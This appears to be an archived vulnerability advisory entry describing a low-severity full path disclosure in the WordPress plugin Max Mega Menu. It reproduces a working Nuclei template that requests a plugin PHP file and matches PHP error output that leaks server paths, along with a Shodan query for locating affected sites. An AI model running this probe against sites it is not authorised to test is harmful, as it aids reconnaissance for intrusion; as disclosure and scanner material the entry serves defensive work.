---
title: 'wp-megamenu-fpd: WordPress Plugin Max Mega Menu (megamenu) - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Plugin Max Mega Menu
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-megamenu-fpd.yaml
biupoc_url: https://poc.biu.life/ti/AH3-I2w4i6bPtlCRA4AVDD0-jTWxOh53ZdzOqlfSbihE6bIRsfvwQJfi2cR5BsYjUl6XckJRhhdoM2j-ikQjctHFr4dDQEZofDom0TM2pGKtZAId7GzTcLqyAoBP4vzy
references:
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20158140394
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-max-mega-menu-megamenu-full-path-disclosure_28530
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-megamenu-fpd.yaml
- https://s4e.io/tools/wordpress-plugin-max-mega-menu-megamenu-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-megamenu-fpd.yaml
---

# wp-megamenu-fpd: WordPress Plugin Max Mega Menu (megamenu) - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AH3-I2w4i6bPtlCRA4AVDD0-jTWxOh53ZdzOqlfSbihE6bIRsfvwQJfi2cR5BsYjUl6XckJRhhdoM2j-ikQjctHFr4dDQEZofDom0TM2pGKtZAId7GzTcLqyAoBP4vzy) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Plugin Max Mega Menu
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Plugin Max Mega Menu plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-megamenu-fpd

info:
  name: WordPress Plugin Max Mega Menu (megamenu) - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin Max Mega Menu plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/megamenu/
  metadata:
    max-request: 1
    verified: true
    shodan-query: html:"/plugins/megamenu"
  tags: debug,wordpress,fpd,megamenu,wp-plugin,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/megamenu/integration/zerif/functions.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Fatal error", "Uncaught Error:", "/plugins/megamenu/")'
        condition: and
# digest: 4a0a00473045022100eae71cc4c70ae8c555fcf748c6a20fbc0cb6b2f5ce0722494c14d6c769b66c4402205284de727328f580027da188ef44e8a9cf926fbaead6216e389a1a29fb0214d0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-megamenu-fpd-wordpress-plugin-max-mega-menu-megamenu-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-megamenu-fpd-wordpress-plugin-max-mega-menu-megamenu-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-megamenu-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20158140394
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-plugin-max-mega-menu-megamenu-full-path-disclosure_28530
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-megamenu-fpd.yaml
- https://s4e.io/tools/wordpress-plugin-max-mega-menu-megamenu-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-megamenu-fpd.yaml
